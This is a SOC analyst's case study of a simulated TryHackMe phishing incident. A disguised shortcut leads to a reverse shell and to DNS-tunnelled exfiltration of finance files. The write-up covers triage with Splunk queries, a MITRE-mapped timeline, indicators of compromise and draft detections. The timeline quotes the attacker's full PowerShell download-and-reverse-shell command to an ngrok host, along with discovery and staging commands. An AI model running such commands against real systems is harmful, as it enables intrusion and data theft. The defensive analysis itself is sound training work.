# Case Study: Phishing to DNS Exfiltration — CEO Workstation Compromise

**Environment:** TryHackMe SOC Simulator — *Phishing Unfolding* (Medium) · Splunk SIEM · Sysmon + email telemetry
**Role:** Tier 1/2 SOC analyst — alert triage, investigation, case reporting
**Outcome:** 35/35 alerts closed · **100% true-positive accuracy · 100% false-positive accuracy** · mean dwell time 2 minutes · result: *"Security breach prevented"*

> All hosts, users, domains and data below come from a simulated corporate network. No real organisation or person is involved.

---

## Summary

A phishing email posing as an overdue invoice reached the CEO of a small e-commerce company. Twenty minutes later, the CEO opened a disguised shortcut inside the attached zip. The shortcut launched PowerShell, which downloaded powercat and opened a reverse shell through an ngrok tunnel. Over the next five minutes the attacker ran host and account discovery, dropped PowerView, mapped the finance file share, copied investor and client records into a staging folder, zipped them, and exfiltrated the archive by encoding it into DNS queries to an attacker-controlled domain.

The queue held 35 alerts. 20 were noise (spam with no payload and normal Windows processes caught by broad detection rules). 15 were the attack. I classified all 35 correctly, linked the 15 true positives into one incident, and wrote an escalation report for each.

---

## Skills demonstrated

- Alert triage under time pressure: separating noise from signal across email and endpoint alerts
- Splunk SPL for pivoting, timelining and aggregation
- Windows process-tree analysis (Sysmon Event IDs 1, 11, 15, 22) against a known-good parent-child baseline
- Recognising living-off-the-land tradecraft: `.lnk` droppers, `IEX DownloadString`, `net use`, `Robocopy`, `nslookup`
- Detecting and proving DNS tunnelling exfiltration by decoding base64 subdomains
- MITRE ATT&CK mapping across the full kill chain
- Writing escalation-ready case reports with IOCs and remediation

---

## Approach

1. **Recon before triage.** Read the environment documentation first. Built a user-to-host map (needed to connect an email recipient to the endpoint where a payload runs) and noted the handover warning about a marketing campaign that would generate themed spam.
2. **Triage each alert against what the rule actually detects.** The email rule matched on unusual TLDs only. The process rule flagged any "uncommon" parent-child pair, including normal Windows behaviour.
3. **Filter on the field that separates threat from noise.** For email, that field was the attachment:

   ```spl
   index=* datasource=email attachment!=None
   | table timestamp direction sender recipient subject attachment content
   ```
   This cut 41 email events to the 2 that mattered.

4. **Rebuild the attack from one host timeline.** Once the payload email was identified, a single sorted Sysmon query on the recipient's host explained every later alert:

   ```spl
   index=* host.name="win-3450" datasource=sysmon
   | sort timestamp
   | table timestamp event.code process.parent.name process.name process.command_line file.path
   ```

5. **Link alerts into one incident.** Every High-severity alert shared the same host and the same parent PowerShell PID within a five-minute window. Each report references the root alert.

---

## Attack timeline

| Time | Stage | Evidence | ATT&CK |
| --- | --- | --- | --- |
| 16:59:28 | Initial access | Email from `john@hatmakereurope.xyz` to the CEO: "FINAL NOTICE: Overdue Payment", attachment `ImportantInvoice-Febrary.zip` | T1566.001 |
| 17:19:22 | Delivery | Outlook writes the zip to the INetCache folder (Sysmon 11) | — |
| 17:19:33 | User execution | Explorer opens `invioce.pdf.lnk` from the extracted zip (Sysmon 15) | T1204.002 |
| 17:19:34 | Execution + C2 | `powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('…/powercat.ps1'); powercat -c 2.tcp.ngrok.io -p 19282 -e powershell"` | T1059.001, T1105, T1572 |
| 17:19:50 – 17:20:19 | Discovery | `systeminfo`, `whoami`, `whoami /priv`, `net user`, `net localgroup` | T1082, T1033, T1087.001, T1069.001 |
| 17:20:45 | Tooling | `PowerView.ps1` written to Downloads | T1087.002 |
| 17:22:53 | Lateral access | `net use Z: \\FILESRV-01\SSF-FinancialRecords` | T1021.002 |
| 17:23:40 | Collection | `Robocopy.exe . C:\Users\<ceo>\downloads\exfiltration /E` copies InvestorPresentation2023.pptx and ClientPortfolioSummary.xlsx | T1039, T1074.001 |
| 17:23:51 | Cleanup | `net use Z: /delete` | T1070 |
| ~17:24 | Staging | `exfilt8me.zip` created | T1560 |
| 17:24:38 – 17:24:54 | Exfiltration | 10 × `nslookup <base64-chunk>.haz4rdw4re.io` from the same PowerShell PID | T1048.003, T1071.004, T1132.001 |

### Proving the exfiltration

A single `nslookup` is not proof that data left. The proof came from decoding the subdomain labels in order:

- The first chunk begins `UEsDB`, which is base64 for `PK`, the magic bytes of a ZIP file.
- Later chunks decode to the strings `ClientPortfolioSummary.xlsx` and `InvestorPresentation2023.pptx`.

That ties the DNS traffic directly to the staged archive and the files stolen from the share.

---

## Separating the noise (20 false positives)

| Pattern | Why it was benign |
| --- | --- |
| Scam/spam emails from `.me`, `.xyz`, `.online` domains | No attachment, no link, no data request; identical text sent to many users in both directions |
| `services.exe → TrustedInstaller.exe` (C:\Windows\servicing\) | Windows Modules Installer service |
| `svchost.exe → taskhostw.exe KEYROAMING` / `NGCKeyPregen` | Built-in Credential Roaming and Windows Hello scheduled tasks |
| `services.exe → WUDFHost.exe` | User-mode driver framework host |
| `svchost.exe → rdpclip.exe` | RDP clipboard helper, starts with every RDP session |
| `services.exe → svchost.exe -k wsappx -p` | Store app deployment service group |

Each FP report recommended a specific rule tuning (for example, allowlisting a known-good parent-child pair) so the next analyst sees less noise.

---

## Indicators of compromise

| Type | Value |
| --- | --- |
| Sender | `john@hatmakereurope.xyz` |
| Attachment | `ImportantInvoice-Febrary.zip` → `invioce.pdf.lnk` |
| Download URL | `https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1` |
| C2 | `2.tcp.ngrok.io:19282` |
| Exfiltration domain | `haz4rdw4re.io` |
| Files | `Downloads\PowerView.ps1`, `Downloads\exfiltration\exfilt8me.zip` |
| Accessed share | `\\FILESRV-01\SSF-FinancialRecords` |

---

## Recommended response

1. Isolate the CEO's workstation and terminate the attacker's PowerShell process tree.
2. Reset the CEO's credentials and revoke active sessions.
3. Block and sinkhole `haz4rdw4re.io`, `hatmakereurope.xyz` and ngrok tunnel endpoints at DNS, proxy and firewall.
4. Purge the phishing email from all mailboxes and check for other recipients.
5. Review file-server access logs, restrict the finance share, and treat the two documents as disclosed (legal and data-owner notification).
6. Collect forensic artifacts, then reimage the host.

## Detection improvements

These are draft detections written from this investigation. They have not been tested against production data.

**`.lnk` or Office/Explorer spawning PowerShell with download cradles**

```spl
index=* datasource=sysmon event.code=1 process.name="powershell.exe"
  process.parent.name IN ("explorer.exe","OUTLOOK.EXE","WINWORD.EXE","EXCEL.EXE")
  (process.command_line="*DownloadString*" OR process.command_line="*IEX*" OR process.command_line="*-enc*")
| table timestamp host.name process.parent.name process.command_line
```

**DNS tunnelling via nslookup with long encoded labels**

```spl
index=* datasource=sysmon event.code=1 process.name="nslookup.exe"
| rex field=process.command_line "nslookup\.exe\"?\s+(?<query>\S+)"
| eval first_label=mvindex(split(query,"."),0), label_len=len(first_label)
| where label_len >= 25
| stats count dc(first_label) as unique_labels values(process.parent.name) as parents by host.name
| where count >= 3
```

**Tuning the noisy rules:** require an attachment or URL for the external-email rule, and allowlist the known-good pairs in the table above for the parent-child rule.

---

## What I'd do differently on a live SOC

- Enrich every external domain and IP with threat intelligence before closing, and record the verdict source.
- Pull DNS server logs (not just endpoint process events) to confirm the queries actually left the network and to size the exfiltrated data.
- Check whether the reverse shell user had access to other shares before the attacker was cut off.
